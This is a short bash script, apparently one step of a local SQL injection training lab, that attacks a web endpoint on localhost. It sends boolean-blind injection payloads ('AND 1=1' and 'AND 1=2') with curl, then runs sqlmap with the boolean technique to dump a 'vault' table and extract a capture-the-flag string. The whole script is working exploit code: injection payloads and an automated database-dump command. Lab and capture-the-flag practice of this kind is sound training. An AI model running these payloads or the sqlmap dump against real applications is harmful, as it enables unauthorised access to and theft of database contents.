#!/usr/bin/env bash
# 09 Boolean-blind SQL injection from a Kali terminal: see the TRUE/FALSE difference with curl, then sqlmap -technique=B.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/blind/check
curl -s -G $U --data-urlencode "username=admin' AND 1=1-- -"; echo "   <- TRUE"
curl -s -G $U --data-urlencode "username=admin' AND 1=2-- -"; echo "   <- FALSE"
sqlmap -u "$U?username=admin" -p username --batch --dbms=sqlite --technique=B --dump -T vault --flush-session \
  --output-dir /tmp/wk/sqlmap --disable-coloring 2>&1 | grep -E 'Type:|Payload:|retrieved: FLAG' | tee /tmp/wk/w09
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w09 | head -1)"
